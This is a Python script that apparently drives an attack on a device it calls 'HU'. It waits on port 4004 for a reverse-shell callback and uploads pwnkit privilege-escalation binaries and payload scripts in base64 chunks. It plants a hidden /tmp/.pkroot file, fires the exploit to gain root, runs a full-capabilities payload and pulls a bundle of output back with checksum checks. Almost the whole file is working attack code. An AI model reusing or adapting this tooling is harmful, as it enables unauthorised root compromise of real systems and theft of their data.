import socket, time, base64, os, hashlib, re
# escalate-driver.py — driver for the full-caps fc_payload pivot. Pushes module+launcher, pushes
# fc_payload.sh + root_fc.sh, fires pwnkit → root_fc runs premise + systemd-run fc_payload
# (full caps) → bundles outputs. Then robustly pulls the ONE bundle + proof.
PORT=4004
BINS=[("/tmp/pwnkit_static","/tmp/pwnkit_static"),("/tmp/pwnkit_gconv.so","/tmp/pwnkit_gconv.so")]
_HERE=os.path.dirname(os.path.abspath(__file__))   # setup/pwnkit/ (fallbacks; run-*.sh normally sets these)
ROOT_FC=os.environ.get("ROOT_FC",os.path.join(_HERE,"pivot-fullcaps.sh"))
FC_PAYLOAD=os.environ.get("FC_PAYLOAD",os.path.join(_HERE,"payload-fullcaps.sh"))
OUT=os.environ.get("FC_OUT",os.path.expanduser("~/mbtk_artifacts/fc"))
def send(conn,cmd,wait=2,cap=2_000_000):
    conn.sendall((cmd+"\n").encode()); time.sleep(wait); out=b""; conn.settimeout(5)
    try:
        while True:
            c=conn.recv(65536)
            if not c: break
            out+=c
            if len(out)>cap: break
    except: pass
    return out.decode("utf-8","replace")
def drain(conn):
    conn.settimeout(0.3)
    try:
        while True:
            if not conn.recv(65536): break
    except: pass
def pdrain(conn):
    t=conn.gettimeout(); drain(conn); conn.settimeout(t if t else 5)
def push(conn,local,hu):
    b=base64.b64encode(open(local,"rb").read()).decode()
    send(conn,f"rm -f {hu}.b64",wait=0.5); CH=4000
    old=conn.gettimeout(); conn.settimeout(180); n=0
    for i in range(0,len(b),CH):
        conn.sendall((f"echo -n '{b[i:i+CH]}' >> {hu}.b64\n").encode()); time.sleep(0.05); n+=1
        if n%40==0: pdrain(conn)
    pdrain(conn); conn.settimeout(old if old else 5)
    print(f"[push {hu}]",send(conn,f"base64 -d {hu}.b64 > {hu}; chmod 755 {hu}; wc -c {hu}",wait=3).strip()[-50:],flush=True)
def recv_blob(conn,endmark,deadline_s=600):
    conn.settimeout(5); buf=b""; em=endmark.encode(); end=time.time()+deadline_s
    while time.time()<end:
        try:
            c=conn.recv(262144)
            if c:
                buf+=c
                if em in buf: break
            else: time.sleep(0.2)
        except socket.timeout: continue
        except: time.sleep(0.2); continue
    return buf.decode("utf-8","replace")
def pull_verify(conn,src,dst):
    drain(conn)
    md=send(conn,f"md5sum {src} 2>/dev/null",wait=2); mm=re.search(r'([0-9a-f]{32})',md); humd5=mm.group(1) if mm else None
    if humd5 is None: print(f"[fc] {src}: missing on HU",flush=True); return False
    tag=re.sub(r'\W','_',os.path.basename(src)) or "fc"; Sl="@@S_"+tag+"@@"; El="@@E_"+tag+"@@"
    for att in range(1,4):
        drain(conn)
        # markers from shell vars -> the literal sentinel appears ONLY in real output, never in the echoed command line
        conn.sendall((f"A=@@; B=@@; echo ${{A}}S_{tag}${{B}}; base64 {src} 2>/dev/null; echo ${{A}}E_{tag}${{B}}\n").encode())
        blob=recv_blob(conn,El,600); i=blob.rfind(Sl); j=blob.find(El,i+len(Sl)) if i>=0 else -1
        if i<0 or j<0: print(f"[fc] {src}: attempt {att} markers missing ({len(blob)} chars)",flush=True); continue
        try: raw=base64.b64decode("".join(blob[i+len(Sl):j].split()))
        except Exception as e: print(f"[fc] {src}: attempt {att} decode fail {e}",flush=True); continue
        dmd5=hashlib.md5(raw).hexdigest()
        if dmd5==humd5:
            os.makedirs(os.path.dirname(dst),exist_ok=True); open(dst,"wb").write(raw)
            print(f"[fc] bundle {len(raw)}B HU={humd5} OK -> {dst}",flush=True); return True
        print(f"[fc] {src}: attempt {att} MD5 MISMATCH got={dmd5} -> retry",flush=True)
    print(f"[fc] {src}: FAILED after 3 attempts",flush=True); return False
def main():
    os.makedirs(OUT,exist_ok=True)
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.bind(("0.0.0.0",PORT)); s.listen(5); s.settimeout(90)
    print("listening :4004 — fire now",flush=True)
    try: conn,a=s.accept()
    except socket.timeout: print("No callback.",flush=True); return
    print("shell",a,flush=True); conn.settimeout(5); time.sleep(1); drain(conn)
    print("[id]",send(conn,"id").strip()[-40:],flush=True)
    for loc,hu in BINS: push(conn,loc,hu)
    push(conn,FC_PAYLOAD,"/tmp/fc_payload.sh")
    push(conn,ROOT_FC,"/tmp/root_pulls.sh")
    pb=base64.b64encode(b"sh /tmp/root_pulls.sh\n").decode()
    send(conn,f"printf %s '{pb}' | base64 -d > /tmp/.pkroot; chmod 755 /tmp/.pkroot; echo PKROOT_SET")
    print("[fire]",send(conn,"rm -f /tmp/pk_proof.txt; cd /tmp && /tmp/pwnkit_static /tmp/pwnkit_gconv.so 2>&1 | tail -2; echo FIRED",wait=12).strip()[-150:],flush=True)
    time.sleep(3); drain(conn)
    print("=== PREMISE/PROOF ===",flush=True); print(send(conn,"cat /tmp/pk_proof.txt 2>&1",wait=3).strip(),flush=True)
    pull_verify(conn,"/tmp/artifacts/fc_bundle.txt",os.path.join(OUT,"fc_bundle.txt"))
    print("[fc] done",flush=True); conn.close(); s.close()
main()
